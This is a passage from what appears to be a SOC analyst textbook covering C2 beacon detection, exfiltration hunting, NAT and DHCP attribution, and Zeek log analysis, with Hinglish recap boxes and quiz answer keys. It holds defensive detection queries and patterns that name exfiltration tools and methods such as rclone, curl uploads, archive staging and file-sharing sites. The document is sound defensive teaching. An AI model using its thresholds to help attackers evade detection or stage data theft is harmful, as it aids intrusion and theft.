- Analyze temporal regularity using **inter-arrival times (`delta`)**, **Coefficient of Variation (`CV = stdev / mean`)**, and time-bin histograms.
- Engineer multi-signal flow features (**duration**, **bytes sent/received ratio**, **packet-size distribution**, **JA3/JA4**, **rare ASN / first-seen / Newly Registered Domain**).
- Filter **legitimate beaconing False Positives** (NTP, EDR agents, Slack/Teams keepalives, OS updates, LB health checks).
- Detect **Data Exfiltration clues** (asymmetric upload ratio, upload after `zip`/`7z` creation, DNS->TLS sequence, off-hours cloud uploads) and pivot from NetFlow -> Zeek -> PCAP -> Endpoint PID.

Prerequisites: Chapters 70 (NTA) and 71 (DNS C2).

---

## 72.1 Beaconing Mechanics, Jitter & Temporal Statistics (P4-122 to P4-126)

### What Is Jitter and How Do Analysts Catch It?
If malware phones home every `60.0s` like a metronome, a naive SIEM rule spots `delta == 60`. Attackers therefore add **30% jitter**, causing sleep intervals to vary randomly between `42s` and `78s`.
- **Why Jitter Still Fails Against Statistical Hunting:** Over 12–24 hours (say, 1,000 callbacks), randomized jitter forms a tight symmetric **bell curve / uniform cluster** around `60s` with consistent small payload sizes!
- **Coefficient of Variation (`CV = stdev(delta) / mean(delta)`):**
  - `CV = 0.0` -> Exact fixed metronome beacon (`60s, 60s, 60s` -> suspicious or scheduled monitor!).
  - `CV < 0.25` with high `count` over `>= 4 hours` and consistent small `orig_bytes` -> **Strong jittered C2 beacon candidate**!
  - Human browsing has chaotic intervals (`CV > 1.0`, random bursts while clicking, zero activity overnight).

### Rare & Suspicious Destination Context (Don't Alert on Time Alone!)
Always join temporal regularity with **Destination Rarity**:
- **Prevalence / Peer-Group Frequency:** Only **1–3 internal hosts** out of 5,000 employees talk to `198.51.100.77` or `portal-cdn-sync.xyz`!
- **Domain Age & Newly Observed Certificates:** Domain registered `< 30 days` ago or self-signed / Let's Encrypt cert issued yesterday.
- **Direct IP-Only TLS (`No SNI` / Raw IP in URL)** or unusual hosting ASN (bulletproof VPS like DigitalOcean/Contabo/Hetzner for a finance workstation!).

> **SAMJHO (Hinglish)**
> Attacker agar C2 par **30% Jitter** laga de (matlab 60 sec ki jagah kabhi 45s, kabhi 72s par call kare), tab bhi pakda jaata hai! Kaise? **12–24 ghante ka data dekho:** normal insaan raat 3 baje har ~60 sec par fix small bytes nahi bhejta, jabki beacon 24/7 ek **tight cluster (`CV < 0.25`)** banata hai — aur jab usko **Rare Destination (`only 1 host in company talking to newly registered VPS`)** ke saath jodo to false positives lagbhag zero ho jaate hain!

---

## 72.2 Legitimate Beaconing False Positives (P4-127)

Expect these noisy beacons in every real enterprise SIEM—never escalate them blindly without checking host role & process:
- **EDR / MDM / Monitoring Agents:** CrowdStrike, Defender, Splunk Universal Forwarder, SCCM heartbeat every `30–300s`.
- **NTP Polling (`UDP 123`)** & **Load Balancer Health Checks (`HTTP GET /health`)**.
- **Cloud Sync & Messaging Keepalives:** OneDrive, Teams, Slack, Chrome background sync (distinguished by **high prevalence** across hundreds/thousands of employees and **well-known signed vendor ASNs**!).

---

## 72.3 Data Exfiltration Flow Clues & End-to-End Pivot (P4-128 to P4-131)

| Exfiltration Signal | Telemetry Clue | Investigation Pivot |
| :--- | :--- | :--- |
| **Asymmetric Byte Ratio** | `orig_bytes / (orig_bytes + resp_bytes) > 0.85` on large transfer (`> 50 MB`) | Check proxy `POST`/`PUT` or TLS `SNI` to unauthorized file-sharing (`mega.nz`, `transfer.sh`, personal S3) |
| **DNS -> TLS Sequence** | First-seen domain DNS lookup immediately followed by large outbound encrypted flow | Correlate Zeek `dns.log` -> `conn.log` (`uid`/5-tuple) -> `ssl.log` |
| **Archive-Then-Upload** | Endpoint EDR shows `7z.exe` / `tar` / `rar` creating archive, followed minutes later by `curl`/`rclone` upload | Join Sysmon Event ID `11` (FileCreate) + Event ID `3` (NetworkConnect) with firewall bytes |
| **Off-Hours Repeated Chunks** | 10 MB uploaded cleanly every 15 minutes from `01:00–04:00` local time | Throttled `rclone` / `BITSAdmin` exfil avoiding single-transfer size alerts |

### Splunk SPL: Hunting Jittered C2 Beacons (Inter-Arrival `streamstats` + `stdev`)
```spl
index=firewall OR index=zeek_conn action=allowed
| where src_ip LIKE "10.%" AND NOT cidrmatch("10.0.0.0/8", dest_ip)
| sort 0 src_ip, dest_ip, dest_port, _time
| streamstats current=f last(_time) as prev_time by src_ip, dest_ip, dest_port
| eval delta = _time - prev_time
| where isnotnull(delta) AND delta > 5 AND delta < 7200
| stats count avg(delta) as mean_sec stdev(delta) as std_sec stdev(bytes_out) as std_bytes sum(bytes_out) as total_out dc(src_ip) as host_spread by src_ip, dest_ip, dest_port
| eval cv = round(std_sec / mean_sec, 3)
| where count >= 30 AND cv < 0.25 AND host_spread <= 3
| sort cv, -count
```

---

## Lab 72.1: Calculate Beacon Periodicity & Exfil Ratio in Shell / `tshark`

```bash
# 1. Extract timestamps of repeated connections to a suspicious external IP from PCAP to spot interval
tshark -r beacon.pcap -Y "ip.dst == 198.51.100.77 && tcp.flags.syn == 1 && tcp.flags.ack == 0" \
  -T fields -e frame.time_epoch | awk 'NR>1 {printf "%.2fs\n", $1-prev} {prev=$1}' | head -n 20

# 2. Check Zeek conn.log for high-upload asymmetric outbound flows (> 5MB out, >80% upload)
awk -F'\t' '$1 !~ /^#/ && $10 > 5000000 && ($10 / ($10 + $11 + 1)) > 0.80 {print $3, $5, $6, "UP="$10, "DN="$11}' conn.log
```

---

## Common Mistakes

1. Hunting beacons over a 10-minute window (`minimum observation window` too short!) — a `5-minute` sleep beacon needs **4–24 hours** of telemetry to accumulate statistically valid intervals.
2. Ignoring **jitter** (`delta == 60` exact match only) — modern C2s randomize sleep by `15–40%`.
3. Escalating Teams/OneDrive/Windows-Update keepalives without filtering by **organizational prevalence** (`dc(src_ip) <= 3`) and vendor ASN reputation.

---

## Chapter 72 Summary

- Catch jittered beacons over 4–24 hour windows using **inter-arrival `stdev / mean` (`CV < 0.25`)**, consistent small byte lengths, and **destination rarity** (`<= 3` internal hosts).
- Eliminate benign beacons (EDR/NTP/OneDrive/LB health checks) via peer-group prevalence baselines and signed ASN reputation.
- Spot data exfiltration via **asymmetric outbound byte ratios**, **DNS-then-TLS timing**, off-hours transfers, and endpoint archive-creation correlation (`7z` + `rclone`/`curl`).

> **SAMJHO (Hinglish)**
> Beaconing & Exfiltration hunting ka 3-step formula:
> 1. **Time:** Kam se kam `4–24 hours` ka data lo, `delta` ka **`CV = stdev/mean < 0.25`** nikaalo (jitter pakda jayega!).
> 2. **Rarity:** Agar 1,000 mein se sirf 1-2 hosts us external VPS/naye domain par jaa rahe hain = High Signal! (Teams/Windows Update par 500+ hosts jaate hain).
> 3. **Exfil:** `orig_bytes / total_bytes > 0.80` ya raat ke 2 baje `7z`/`rclone` upload = Data Theft containment start!

---

## Chapter 72 Questions

### Section A: Multiple Choice
1. Malware configures a `120s` C2 sleep with `25%` jitter. Which statistical metric best detects this periodicity over a 12-hour log window?
   A. Checking only for exact `120.0s` deltas
   B. Computing the **Coefficient of Variation (`stdev(delta) / mean(delta) < 0.25`)** combined with low host prevalence
   C. Measuring ICMP TTL values
   D. Counting SYN-ACK packets only
2. Out of 2,000 corporate laptops, only **one** finance laptop shows 400 regular outbound TLS callbacks over 12 hours to a 4-day-old domain hosted on a consumer VPS. What reduces the likelihood this is a benign OneDrive/Windows Update beacon?
   A. TCP uses port 443
   B. Extremely low organizational prevalence (`1 host`), fresh domain age, and non-enterprise hosting ASN
   C. Packets contain TLS headers
   D. The laptop uses DHCP
3. Which flow-byte ratio strongly signals outbound data exfiltration rather than typical web browsing?
   A. `orig_bytes = 50 KB`, `resp_bytes = 25 MB`
   B. `orig_bytes = 450 MB`, `resp_bytes = 4 MB` (`> 99%` outbound upload)
   C. `orig_bytes = 1 KB`, `resp_bytes = 1 KB`
   D. Zero bytes both ways

### Section B: Short Answer
1. Why is a 15-minute search window insufficient for hunting low-and-slow C2 beaconing?
2. How does endpoint correlation confirm an "archive-then-upload" exfiltration flow?

### Section C: Scenario
1. Your Splunk beacon hunt outputs two candidates: (a) `10.10.2.5 -> 52.96.x.x:443` (`CV=0.14`, `1,400` internal hosts hitting it), and (b) `10.10.8.91 -> 45.77.x.x:8443` (`CV=0.18`, `1` internal host, `no SNI`, direct IP TLS). Which do you escalate and why?

### Section D: Practical
1. Write an `awk` command on a tab-delimited Zeek `conn.log` (`$3=src`, `$5=dst`, `$6=port`, `$10=orig_bytes`, `$11=resp_bytes`) to list transfers sending more than `10 MB` outbound with upload ratio `> 85%`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Beacons sleeping 5–60 minutes produce only 0–3 connections in 15 minutes—too few data points to measure interval variance reliably. (2) Correlating file creation (`Sysmon 11`: `.zip`/`.7z` created) + process creation (`Sysmon 1`: `7z.exe`, `rclone.exe`, `curl.exe`) + network flow bytes right afterward proves intentional staging and theft.
- **Section C:** Escalate **(b) `10.10.8.91 -> 45.77.x.x:8443`** immediately: only 1 host connects (`rare destination`), direct-IP TLS (`no SNI`), unusual port `8443`, and low `CV=0.18`. Candidate (a) hitting `52.96.x.x` (Microsoft/O365 IP space) across 1,400 hosts is a benign enterprise cloud service keepalive.
- **Section D:** `awk -F'\t' '$1 !~ /^#/ && $10 > 10485760 && ($10/($10+$11+1)) > 0.85 {print $3,$5,$6,$10,$11}' conn.log`

---

# Chapter 73: Analyzing Firewall, Proxy, DNS Logs and NAT Client Attribution

Module 88  |  Index topics P4-132 to P4-141

### Chapter Overview

During an active incident, SOC analysts rarely look at just one log source—they stitch together **Perimeter Firewall**, **Forward Proxy**, **Reverse Proxy / Load Balancer**, **DNS Resolver**, and **DHCP/VPN logs** into one clean timeline. Two traps trip up junior analysts every week: **Timezone / Clock Skew** across sensors and **NAT / Proxy IP Hiding** (`post-NAT` firewall IP masking the real `pre-NAT` infected workstation!).

After this chapter you will be able to:

- Normalize and parse core fields across Firewall (`allow/deny/drop/reject`, zone, NAT), Forward Proxy (`CONNECT`, `URL`, `auth_user`, `TLS_inspected`), Reverse Proxy (`X-Forwarded-For`, `upstream_status`), and DNS Resolver logs.
- Enforce **UTC normalization (`ISO 8601`)** and correct **clock skew** / ingestion-time vs event-time mismatches.
- Perform accurate **Pre-NAT vs Post-NAT**, **DHCP Lease**, and **VPN User Attribution** (avoiding false accusations on shared egress IPs!).
- Join logs across **DNS -> Proxy -> Firewall -> Endpoint** using shared 5-tuples, session IDs, and hostnames.
- Audit log health (dropped events, parsing errors, silent collector outages) and write daily SOC investigation queries.

Prerequisites: Chapters 42 (NAT), 49 (Proxies), and 50 (CGNAT Attribution).

---

## 73.1 Anatomy of Firewall, Forward/Reverse Proxy & DNS Logs (P4-132 to P4-136)

| Log Source | Must-Know Fields | Critical SOC Interpretation Detail |
| :--- | :--- | :--- |
| **Perimeter Firewall** | `timestamp`, `src_ip`, `dst_ip`, `dst_port`, `action` (`allow/deny/drop/reject`), `rule_name`, `zone`, `nat_src_ip`, `nat_src_port`, `bytes`, `app_id`, `reason_code` | **`drop`** = silent discard; **`reject`** = sends RST/ICMP; always verify whether `src_ip` is **pre-NAT or post-NAT**! |
| **Forward Proxy (SWG)** | `client_ip`, **`user`**, `method` (`GET`/`POST`/`CONNECT`), `url`, `http_status`, `user_agent`, `category`, `tls_inspected` | `CONNECT` shows domain+port only if `tls_inspected=false`; if `true`, full URI path & MIME appear! |
| **Reverse Proxy / WAF** | `remote_addr`, `X-Forwarded-For` / `Forwarded`, `vhost`, `uri`, `status`, `upstream_addr`, `upstream_status`, `request_id` | `upstream_status=500` vs `status=200` exposes backend errors masked or handled by edge |
| **DNS Resolver** | `client_ip`, `query`, `qtype`, `rcode` (`NOERROR`, `NXDOMAIN`, `SERVFAIL`), `answers`, `ttl`, `policy_action` (blocked/sinkholed) | If DNS points to internal AD forwarder, resolver sees **DC IP** instead of endpoint IP unless client-subnet/Sysmon 22 is logged! |

> **SAMJHO (Hinglish)**
> Logs padhte waqt 2 classic traps se bachna:
> 1. **DNS Forwarder Trap:** Agar workstation apna DNS request internal Windows AD DC ko bhejta hai aur DC aage external resolver/Umbrella ko forward karta hai, to outer DNS log mein `client_ip = DC_IP` dikhega — bekaar mein Domain Controller ko compromised mat samajh lena! Hamesha internal DC/AD DNS query logs ya Sysmon Event ID 22 check karo!
> 2. **NAT Trap:** Perimeter firewall ke bahar sirf public `nat_src_ip` dikhta hai — asli workstation dhundhne ke liye `pre-NAT src_ip + nat_src_port + UTC time` match karo!

---

## 73.2 Timestamps, Clock Skew & NAT Client Attribution (P4-137, P4-138)

### Time Normalization Rule (`UTC ISO 8601`)
Never compare raw local timestamps directly across boxes! A branch firewall in `IST (+05:30)`, a proxy in `EST (-05:00)`, and AWS CloudTrail in `UTC` will scramble your incident timeline unless your SIEM normalizes every event to **UTC** using **event generation time** (not delayed SIEM `ingestion_time`) and checks **NTP drift / clock skew**.

### Step-by-Step NAT / VPN / DHCP Attribution Chain
Suppose Threat Intel flags a malicious `POST` from your corporate public egress IP `203.0.113.10` at `14:22:08.412 UTC` using `src_port=51902`:
1. **Firewall NAT Session Table:** Lookup `post_nat_ip=203.0.113.10` AND `post_nat_port=51902` at `14:22:08 UTC` -> maps to `pre_nat_ip=10.20.4.88`!
2. **Wait — Was `10.20.4.88` Still the Same Laptop at `14:22:08`?** Check **DHCP Lease Logs** (or **VPN Assign Logs** / ISE 802.1X accounting) for `10.20.4.88` *specifically at `14:22:08 UTC`*! A lease from yesterday might belong to a totally different laptop today!
3. **Verify Authenticated User:** Cross-check Forward Proxy `user` field, AD `4624` logon, or VPN RADIUS username to get final attribution confidence.

---

## 73.3 Cross-Source Correlation & Log Pipeline Health (P4-139 to P4-141)

```text
[Endpoint Sysmon 22/3] -> [Internal DNS Log] -> [Forward Proxy (user+URL)] -> [Perimeter FW (pre->post NAT)] -> [External C2]
```

- **Silent Log Blind Spots (`Log Quality`):** Always monitor **collector heartbeats** (`last_event_age`), dropped syslog UDP packets (always prefer **TCP + TLS syslog** over lossy UDP 514!), multiline stack-trace splits, and parser failures after firewall firmware upgrades (**schema drift**!).

### Daily SOC Investigation Queries (Shell / `jq` / SPL Equivalents)
```bash
# 1. Proxy log triage (JSON): find proxy auth failures, rare categories, and large uploads (>10MB)
jq -r 'select(.bytes_out > 10000000 or .status == 407 or .category == "Newly Registered Domain") | [.timestamp, .user, .client_ip, .method, .url, .bytes_out] | @tsv' proxy.json

# 2. Firewall deny spike: top internal hosts repeatedly blocked outbound (malware C2 retry or scan!)
awk -F',' '$7=="DENY" && $2 ~ /^10\./ {print $2, $4, $5}' fw.csv | sort | uniq -c | sort -nr | head -n 15
```

---

## Lab 73.1: Trace an Attacker Through NAT, Proxy & DNS Logs

```bash
# Given correlated JSON logs (fw.json, proxy.json, dhcp.json):
# 1. Find pre-NAT internal IP matching external alert (post_nat_port=51902, dst=198.51.100.77)
jq -r 'select(.nat_port==51902 and .dst_ip=="198.51.100.77") | [.time_utc, .pre_nat_ip, .dst_ip, .dst_port, .action] | @tsv' fw.json

# 2. Match that pre_nat_ip against DHCP lease active at that exact timestamp to get Hostname & MAC
jq -r 'select(.assigned_ip=="10.20.4.88") | [.lease_start, .lease_end, .mac, .hostname] | @tsv' dhcp.json
```

---

## Common Mistakes

1. Blaming the corporate Domain Controller (`DNS forwarder`) or NAT egress IP instead of tracing `pre-NAT` + `post-NAT port` + active DHCP/VPN lease at the exact UTC timestamp.
2. Plotting an attack timeline using SIEM **ingestion time** instead of original **event time** when a branch collector buffered logs for 45 minutes during a WAN blip!
3. Using lossy **UDP 514** syslog for critical firewall logs without TCP/TLS transport or collector-heartbeat alerting.

---

## Chapter 73 Summary

- Firewall, Forward Proxy, Reverse Proxy, and DNS logs each carry unique attribution pieces (`pre-NAT` IP, authenticated proxy username, `X-Forwarded-For`, `rcode`).
- Normalize all logs to **UTC ISO 8601 event time** and tie dynamic IPs to **exact-timestamp DHCP/VPN leases** + `post-NAT port`.
- Continuously audit **log health** (collector heartbeats, TCP/TLS syslog, parser schema drift) so an alert outage doesn't blind your SOC.

> **SAMJHO (Hinglish)**
> Real SOC attribution ki chain bilkul puzzle ki tarah jodni hoti hai:
> **`External Alert (Public IP + Port + Exact UTC Time)` -> `Firewall NAT log (Pre-NAT Private IP)` -> `DHCP/VPN Lease Log at that exact UTC time (Hostname + MAC)` -> `Proxy/AD Log (Username)`!**
> Aur log timestamps mein hamesha **UTC Event Time** use karo, SIEM Ingestion Time nahi!

---

## Chapter 73 Questions

### Section A: Multiple Choice
1. Threat intel flags outbound C2 traffic from your company's shared public IP `198.51.100.5` at `10:15:22 UTC` on translated source port `44910`. Which two logs reliably identify the exact employee laptop?
   A. Only reverse-DNS PTR records
   B. **Firewall NAT session logs** (matching `nat_port=44910` at `10:15:22 UTC` to `pre-NAT IP`) + **DHCP/VPN lease logs** active at `10:15:22 UTC`
   C. Today's static DNS cache only
   D. SNMP system uptime
2. Why might an external DNS firewall log show your **Active Directory Domain Controller IP** making suspicious external DNS queries?
   A. Domain Controllers run browsers constantly
   B. Endpoints send DNS to the internal AD DNS server, which recursively forwards outbound (`client IP` masked behind the DC!)
   C. NAT replaces all MACs with the DC IP
   D. Syslog converts endpoint IPs into DC IPs
3. What happens if a SIEM correlation rule uses `ingestion_time` instead of `event_time` when a branch firewall reconnects after a 2-hour WAN outage and dumps buffered logs?
   A. Logs become encrypted
   B. Old events appear to happen "now" in bulk, triggering false spike alerts and breaking attack timelines
   C. NAT stops translating ports
   D. Clock skew disappears

### Section B: Short Answer
1. Explain the difference between `drop` and `reject` in firewall log actions.
2. Why should critical firewall/proxy logs ship over **TCP + TLS** or Kafka rather than raw UDP 514?

### Section C: Scenario
1. Your SIEM shows zero firewall deny alerts from Branch C for the past 36 hours, and management assumes Branch C has zero threats. What operational check must you run first before trusting that "quiet" dashboard?

### Section D: Practical
1. Write a `jq` filter on a proxy JSON log (`proxy.json`) to print `timestamp`, `user`, `client_ip`, and `url` for all HTTP `CONNECT` tunnel requests exceeding `5000000` `bytes_out`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) `drop` discards the packet silently without notifying the sender; `reject` discards it and actively sends back an ICMP Unreachable or TCP `RST`. (2) UDP 514 is fire-and-forget (silently drops logs during network congestion/bursts) and unencrypted/unauthenticated; TCP+TLS guarantees delivery and prevents tampering/sniffing.
- **Section C:** Check **Log Quality / Collector Heartbeat** (`last_event_seen`, parser errors, syslog queue backpressure, firewall forwarding status). "Zero alerts" often indicates a dead log forwarder or broken parser after an OS/firewall upgrade rather than zero attacks!
- **Section D:** `jq -r 'select(.method=="CONNECT" and .bytes_out > 5000000) | [.timestamp, .user, .client_ip, .url, .bytes_out] | @tsv' proxy.json`

---

# Chapter 74: Using Zeek (Bro) for SOC Traffic Analysis

Module 89  |  Index topics P4-142 to P4-151

### Chapter Overview

While Suricata/Snort fire alerts when traffic matches a signature, **Zeek** (formerly Bro) takes a completely different approach: it passively watches all network traffic and converts it into structured, linked metadata logs (`conn.log`, `dns.log`, `http.log`, `ssl.log`, `files.log`, `notice.log`)—AND automatically extracts transferred files (`files.log`) for SHA-256 hashing and malware analysis. In modern Tier-2 SOC and Threat Hunting interviews, knowing **Zeek `uid` pivoting** and **`conn_state` / `history` codes** is one of the highest-value skills you can demonstrate.

After this chapter you will be able to:

- Explain Zeek cluster architecture (**Manager**, **Logger**, **Worker** processes via `AF_PACKET` / `PF_RING`) and offline PCAP mode (`zeek -Cr file.pcap`).
- Pivot seamlessly across **Core Zeek Logs** (`conn`, `dns`, `http`, `ssl`, `x509`, `files`, `smb`, `ssh`, `weird`, `notice`) using **`uid`** and **`fuid`**.
- Read Zeek **`conn_state`** codes (`SF`, `S0`, `REJ`, `RSTO`, `RSTR`, `OTH`) and **`history`** strings (`ShADadFf`).
- Leverage Zeek's **File Extraction Framework (`files.log`)** to carve executables/scripts and check hashes automatically.
- Detect attacks with `weird.log` / `notice.log`, ingest JSON Zeek logs into SIEMs, and tune **`capture_loss.log`** via BPF filters.

Prerequisites: Chapters 60 (PCAPs), 70 (NTA), and 71–72 (DNS/Beaconing).

---

## 74.1 Zeek Architecture & Core Log Files (P4-142 to P4-144)

Unlike a signature IDS, Zeek runs protocol parsers (`analyzers`) driven by an asynchronous **event model**. In production clusters, **Workers** sniff packets (`AF_PACKET`), **Manager** coordinates state, and **Logger** writes TSV or **JSON** logs—all linked by a globally unique connection ID (**`uid`**, e.g., `CYv9k23x...`)!

| Zeek Log | What It Records | Top SOC Investigation Use |
| :--- | :--- | :--- |
| **`conn.log`** | Every IP/TCP/UDP/ICMP flow (`uid`, `id.orig_h/p`, `id.resp_h/p`, `service`, `duration`, `orig_bytes`, `resp_bytes`, `conn_state`, `history`) | Beaconing, port scans, exfil ratios, non-standard ports (`service=ssh` on port `443`!) |
| **`dns.log`** | DNS queries, `qtype_name`, `rcode_name`, `answers`, `TTLs` | DNS tunneling, DGA `NXDOMAIN`, Fast-Flux low TTLs |
| **`http.log`** | `host`, `uri`, `method`, `status_code`, `user_agent`, `referrer`, `resp_mime_types` | Web shells, SQLi/XSS URIs, suspicious downloads, `POST` C2 |
| **`ssl.log` & `x509.log`** | TLS version, cipher, **`server_name` (SNI)**, `validation_status`, cert subject/issuer, **JA3/JA3S** | Self-signed/fresh certs, anomalous TLS fingerprints over HTTPS |
| **`files.log`** | Every file seen over HTTP/SMB/FTP/SMTP (`fuid`, `mime_type`, `sha256`, `extracted` filename) | Malware hash lookup on VirusTotal **without touching the endpoint**! |
| **`smb_files.log` / `ssh.log`** | SMB shares/files read or written; SSH client/server versions & auth guesses | Lateral movement (`ADMIN$`), SSH brute force (`auth_attempts`) |
| **`weird.log` & `notice.log`** | Protocol RFC anomalies / IDS-style notices (`Scan::Port_Scan`, `SSL::Invalid_Server_Cert`) | Catching evasion tricks, malformed packets, custom Zeek detections |
| **`capture_loss.log`** | Percentage of TCP packets missed by the sensor (`percent_lost`) | Sensor health check — if `> 1%`, tune workers/BPF immediately! |

---

## 74.2 Decoding `conn.log`: `conn_state` and `history` (P4-145)

Knowing `conn_state` and `history` lets you read an entire TCP story in two fields:

| `conn_state` | Meaning | SOC / IR Signal |
| :--- | :--- | :--- |
| **`SF`** | Normal SYN handshake established AND cleanly closed with FIN | Complete legitimate or completed C2/exfil session |
| **`S0`** | Connection attempt seen (`SYN`), **no reply** (`0` bytes back!) | Blocked by firewall, dead host, or **outbound port scan** |
| **`REJ`** | Connection **rejected** (`SYN` -> `RST` from closed port!) | **Active port scan** hitting closed ports! |
| **`S1`** | Established (`SYN`+`SYN-ACK`+`ACK`), no FIN yet | Long-lived active shell or captured mid-stream |
| **`RSTO` / `RSTR`** | Established, then abruptly aborted via **`RST`** by originator (`RSTO`) or responder (`RSTR`) | Exploit crash, IPS reset injection, or abrupt C2 kill |
| **`OTH`** | Mid-stream traffic seen without initial SYN | **Asymmetric routing** or sensor started mid-session! |

### Reading `history` (Uppercase = Originator/Client, Lowercase = Responder/Server)
`S` = SYN, `h` = SYN+ACK, `A` = ACK, `D` = Originator sent payload, `d` = Responder sent payload, `F`/`f` = FIN, `R`/`r` = RST.
- Example: **`ShADadFf`** = Clean full TCP session where both sides sent payload (`D` and `d`) and closed cleanly (`F`/`f`)!
- Example: **`Sr`** = Originator sent `SYN`, Responder immediately sent `RST` (`REJ` port closed!).
- Example: **`ShAD`** = Handshake finished, client sent payload (`D`), server sent zero app bytes (`no d`) -> potential blind exploit or dropped session!

> **SAMJHO (Hinglish)**
> Zeek `conn.log` interview ka superpower hai! Bas 4 `conn_state` rat lo:
> - **`SF`** = Clean normal session (start se end tak poori baat hui)
> - **`S0`** = `SYN` gaya par koi jawab nahi (firewall drop / dead IP / scan)
> - **`REJ`** = `SYN` gaya aur seedha `RST` aaya (port closed — Nmap scan spike!)
> - **`OTH`** = Bina `SYN` ke beech mein session dikha (asymmetric routing blind spot!)
> Aur **`uid`** se tum `conn.log` -> `http.log` -> `files.log` sab ek second mein jod sakte ho!

---

## 74.3 File Extraction, Pivoting & Sensor Tuning (P4-146 to P4-151)

```bash
# 1. Run Zeek offline against an incident PCAP (JSON output + automatic file extraction!)
zeek -Cr incident.pcap LogAscii::use_json=T policy/frameworks/files/extract-all-files.zeek

# 2. Pivot on a suspicious file MIME type (e.g. Windows EXE 'application/x-dosexec') -> get uid -> check http.log!
jq -r 'select(.mime_type=="application/x-dosexec") | [.fuid, .tx_hosts[0], .rx_hosts[0], .sha256, .conn_uids[0]] | @tsv' files.log
jq -r 'select(.uid=="CYv9k23x...") | [.host, .uri, .user_agent, .status_code] | @tsv' http.log

# 3. Check Zeek conn.log for scans (top sources with S0 or REJ states)
jq -r 'select(.conn_state=="S0" or .conn_state=="REJ") | .["id.orig_h"]' conn.log | sort | uniq -c | sort -nr | head -n 10
```

### Zeek Tuning (`capture_loss.log`)
If `capture_loss.log` shows drops (`percent_lost > 0.5%`), inspect worker imbalance and apply a **BPF filter** (`redef PacketFilter::default_capture_filter = "not (net 10.99.0.0/16)"`) to drop noisy trusted video backups so Zeek captures 100% of high-risk traffic.

---

## Lab 74.1: End-to-End Zeek `uid` Pivot Workflow

```bash
# Given TSV or JSON Zeek logs from a PCAP:
# Step 1: Spot unusual protocols running on wrong ports (conn.log)
jq -r 'select(.service=="ssh" and .["id.resp_p"] != 22) | [.ts, .uid, .["id.orig_h"], .["id.resp_h"], .["id.resp_p"]] | @tsv' conn.log

# Step 2: Find self-signed or expired TLS certificates in ssl.log
jq -r 'select(.validation_status != "ok" and .validation_status != null) | [.uid, .["id.orig_h"], .["id.resp_h"], .server_name, .validation_status] | @tsv' ssl.log

# Step 3: Trace full story for a single uid across ALL Zeek log files in one command!
grep "CYv9k23xABCD" *.log
```

---

## Common Mistakes

1. Treating Zeek as a drop-in replacement for Suricata IPS — Zeek is a **passive network telemetry & scripting analyzer**, not an inline blocking IPS!
2. Using Zeek TSV logs in Splunk/Elastic without enabling **JSON logging** (`LogAscii::use_json=T`), causing brittle regex field breaks during upgrades.
3. Never checking `capture_loss.log` or `weird.log` — missing sensor overloads or protocol evasion anomalies.

---

## Chapter 74 Summary

- Zeek converts raw traffic into linked structured logs (`conn`, `dns`, `http`, `ssl`, `x509`, `files`, `smb`, `ssh`, `weird`, `notice`) tied together by **`uid`**.
- `conn_state` (`SF`, `S0`, `REJ`, `RSTO`, `OTH`) and `history` (`ShADadFf`) expose port scans, firewall blocks, aborted exploits, and asymmetric capture gaps immediately.
- Zeek's File Analysis Framework hashes and carves transferred executables (`files.log`) passively for rapid malware verification.

> **SAMJHO (Hinglish)**
> Zeek aur Suricata ka difference yaad rakho: **Suricata** ek guard hai jo rule match hone par alert/block karta hai; **Zeek** ek CCTV flight-recorder hai jo har protocol (`conn`, `dns`, `http`, `ssl`, `files`) ka structured log banata hai aur shared files ka SHA-256 hash + file carve khud nikal deta hai — `grep <uid> *.log` se poora attack timeline seconds mein mil jaata hai!

---

## Chapter 74 Questions

### Section A: Multiple Choice
1. In Zeek `conn.log`, hundreds of connections from `10.5.1.33` show **`conn_state = REJ`** and **`history = Sr`**. What happened on the wire?
   A. Clean HTTPS file downloads completed
   B. `10.5.1.33` sent `SYN` packets to closed ports and received immediate `RST` replies (**port scan**)
   C. Traffic suffered asymmetric routing mid-stream
   D. DNS tunneling occurred over UDP
2. Which single field links a malware hash inside Zeek **`files.log`** directly back to the exact URL in **`http.log`** and byte totals in **`conn.log`**?
   A. `ttl`
   B. **`uid` / `conn_uids`**
   C. `mtu`
   D. `history`
3. What does **`conn_state = OTH`** (or missing `Sh` in `history`) across many flows in `conn.log` usually signal about your Zeek sensor?
   A. Malware deleted the logs
   B. Zeek only sees one half of asymmetric routed connections or began capturing mid-session
   C. All traffic is UDP
   D. TLS 1.3 broke Zeek

### Section B: Short Answer
1. Compare Zeek's role vs Suricata's role in a layered SOC architecture.
2. What is the security value of Zeek's `service` field inside `conn.log`?

### Section C: Scenario
1. While hunting `http.log`, you see a `GET /update.dat` returning `200 OK`, `resp_mime_types: application/x-dosexec`. How do you quickly find the file's `SHA-256` hash and check if other hosts downloaded the same file without touching any endpoint?

### Section D: Practical
1. Write the Zeek CLI command to process `suspect.pcap` offline in **JSON log format** and automatically extract all carved files.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Suricata is a signature-driven NIDS/NIPS firing rule alerts/blocks; Zeek is a protocol-analysis metadata generator producing linked transaction logs (`conn`, `dns`, `http`, `ssl`, `files`) ideal for deep triage and threat hunting. (2) Zeek detects application protocol dynamically via wire parsers (Dynamic Protocol Detection) rather than port numbers—catching SSH or TLS C2 hiding on non-standard ports (`service=ssh` on `443`).
- **Section C:** Copy the `uid` from `http.log`, grep that `uid` in `files.log` (`conn_uids`) to grab the `sha256` hash, then search `files.log` across the entire organization for that `sha256` to find all other affected hosts and check VT/Threat Intel.
- **Section D:** `zeek -Cr suspect.pcap LogAscii::use_json=T policy/frameworks/files/extract-all-files.zeek`

---

# Chapter 75: Using Suricata for IDS/IPS Monitoring, Rule Writing and Tuning

Module 90  |  Index topics P4-152 to P4-161

### Chapter Overview

**Suricata** is the industry-standard multi-threaded IDS/IPS engine feeding modern SOCs. Unlike legacy single-threaded Snort 2, Suricata scales across CPU cores (`AF_PACKET`/`NFQUEUE`), parses application protocols natively (`http`, `dns`, `tls`, `smb`, `ssh`), and outputs rich **EVE JSON** telemetry (`alert`, `flow`, `http`, `dns`, `tls`, `fileinfo`, `anomaly`). Knowing how to write clean Suricata signatures (`sticky buffers`, `content`, `pcre`, `flowbits`), interpret **EVE JSON**, and tune out false positives without blinding detections makes you immediately effective on a SOC Tier-2 or Detection team.

After this chapter you will be able to:

